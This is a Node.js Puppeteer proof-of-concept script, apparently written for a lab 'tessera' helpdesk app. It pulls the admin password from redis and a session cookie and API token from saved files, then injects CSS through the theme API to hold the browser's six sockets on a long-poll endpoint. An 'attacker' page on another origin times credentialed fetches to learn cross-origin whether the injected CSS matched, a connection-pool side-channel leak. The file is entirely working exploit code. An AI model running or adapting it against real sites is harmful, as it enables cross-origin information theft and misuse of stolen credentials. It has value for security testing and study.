// Verifies: admin page CSS can hold helpdesk's 6 sockets with /api/live/poll,
// and a files-origin page observes it by fetch completion counts.
const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');

const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];

function setTheme(value) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify({ primary: value });
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject); req.end(body);
  });
}

const matchCSS = n => `red;background-image:${Array.from({ length: n }, (_, i) => `url(/api/live/poll?timeout=3000&o=${i})`).join(',')};`;
const noMatchCSS = `red;background-image:none;`;

(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.OLT_CHROME || '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin');
  await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });

  const attacker = await browser.newPage();
  await attacker.goto(FILES + '/');

  async function round(css) {
    await setTheme(css);
    return attacker.evaluate(async helpdesk => {
      const w = window.open(helpdesk + '/settings', 'p');
      const t0 = performance.now();
      const started = [];
      const done = [];
      for (let i = 0; i < 6; i++) {
        started.push(performance.now());
        fetch(`${helpdesk}/api/live/poll?timeout=0&q=${i}&t=${Date.now()}`, { mode: 'no-cors', credentials: 'include' })
          .then(() => done.push(performance.now() - started[i]))
          .catch(() => done.push(performance.now() - started[i]));
      }
      await new Promise(r => setTimeout(r, 700));
      const fast = done.filter(x => x < 400).length;
      if (w) w.close();
      return { fast, done: done.map(Math.round) };
    }, HELPDESK);
  }

  const a = await round(noMatchCSS);
  await new Promise(r => setTimeout(r, 1200));
  const b = await round(matchCSS(6));
  await new Promise(r => setTimeout(r, 1200));
  const c = await round(matchCSS(3));
  console.log('NO-MATCH', a);
  console.log('MATCH-6 ', b);
  console.log('MATCH-3 ', c);
  await browser.close();
})();
